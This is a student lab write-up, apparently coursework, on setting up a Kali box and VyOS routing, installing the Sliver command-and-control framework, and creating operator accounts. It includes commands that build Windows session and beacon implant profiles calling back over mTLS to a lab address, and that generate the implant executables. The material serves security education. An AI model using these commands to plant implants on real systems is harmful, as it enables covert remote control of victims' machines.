# Setting up the Kali Box

To start things off I made sure that the Kali box was connected to my LAN cable and I added the following for network settings:

Setting VyOS rules:

```
set interfaces ethernet eth0 address 192.168.1.3/24
set protocols rip interface eth0
set protocols rip network 192.168.1.1/24
set protocols static route 0.0.0.0/0 next-hop 192.168.1.3
set service dns forwarding allow-from 192.168.1.1/24
set service dns forwarding listen-address 192.168.1.1
set service dns forwarding system
set service ssh listen-address 0.0.0.0
set system name-server 192.168.1.1
delete protocols static route 0.0.0.0/0 next-hop 192.168.1.1 (had added this on accident)
set nat source rule 10 source address 192.168.1.0/24
```

note: if there is an `ign` next to a file being downloaded on the terminal that means that file is being ignored

![image](https://github.com/user-attachments/assets/35cfa7ef-6676-4d3a-b668-b4b8ee8e07e1)

Restart the network and the box will now be connected to the internet and we can move forward.

***
# Installing and working with Sliver:

Installed Sliver using `sudo apt install sliver --fix-missing`

To get into Sliver enter `sliver-server`:

![image](https://github.com/user-attachments/assets/61180543-e107-48d0-85f9-76c09d120552)

Deliverable 1.1:

What is the protocol and port number that the server is running on and can we change it to something different?

The protocol is `TCP` and the port number is `31337`. Yes it can be changed to something different by using the `listners` commands to change it. But more on that later.
 
![image](https://github.com/user-attachments/assets/048f747f-a86c-4b44-bd91-72681e351c83)

Creating a new operator on the "sliver-server" tab so I can use "sliver-client" on another window:

Command used:

![image](https://github.com/user-attachments/assets/1e5cefb1-a182-43b3-a112-af78b05c512b)

To run "sliver-client" the following should be entered:

![image](https://github.com/user-attachments/assets/68b98f82-5182-42e8-b7d8-a279ac5e413f)

Then entering `sliver-client` on the command line should connect you:

![image](https://github.com/user-attachments/assets/1c16997d-e13d-4953-a811-3e85b887b1db)

Although nothing else should be running it is important to check that there are no more sessions running 

![image](https://github.com/user-attachments/assets/79c3170a-3ca1-4b3d-854a-b9837fdd3f35)

***
# Task 2 Creating and using implants:

First off we need to create a profile. We can do so by entering `profiles new --mtls 192.168.1.10 --format exe --os windows --arch amd64 windows-session` into the command line

Breakdown of the options (from the google doc):
- new: to tell Sliver we want to create a new profile
- mtls: the type of communication channel to be used
- format: the type of implant
- os: the targeted operating system
- arch: the architecture used by our targeted system
- windows-session: the name of our new profile (it could be anything of your choice)

![image](https://github.com/user-attachments/assets/3206b0eb-bde4-4f9f-8eed-750a8920d333)


Next we need to make the beacon profile which is done by entering `profiles new beacon --mtls 192.168.1.10 --format exe --seconds 5 --jitter 3 --os windows --arch amd64 windows-beacon`

Breakdown of the new options (from the google doc):
- seconds: duration to connect back to the C2
- jitter: randomize the call back to home
- windows-beacon: the name used for this profile (it could be anything of your choice)

![image](https://github.com/user-attachments/assets/22e6fd98-9b92-4ab1-92ea-fa08d29aec97)

We can ensure these went through properly by using the `profiles` command. This should present you with all the profiles.

Deliverable 2.1:

![image](https://github.com/user-attachments/assets/48f02503-919a-444f-9aae-b9e959fbc35d)

We can generate a beacon implant by using these 2 commands:

```
profiles generate --save ~/Public/imp1.exe windows-session
profiles generate --save ~/Public/beacon1.exe windows-beacon
```
note: I accidentally named my profile "windowws-session" (2 W's) instead of "widows-session" (1 W's) this doesn't cause issues but the commands might be different from what's shown in the pictures.

![image](https://github.com/user-attachments/assets/3582407b-9e0a-46a3-b409-b79580f5144b)

![image](https://github.com/user-attachments/assets/9c8983c1-0d7c-480a-b4de-1359e7681962)

Deliverable 2.2:

![image](https://github.com/user-attachments/assets/81a7680a-56dd-49cd-bd09-90c848b8a693)
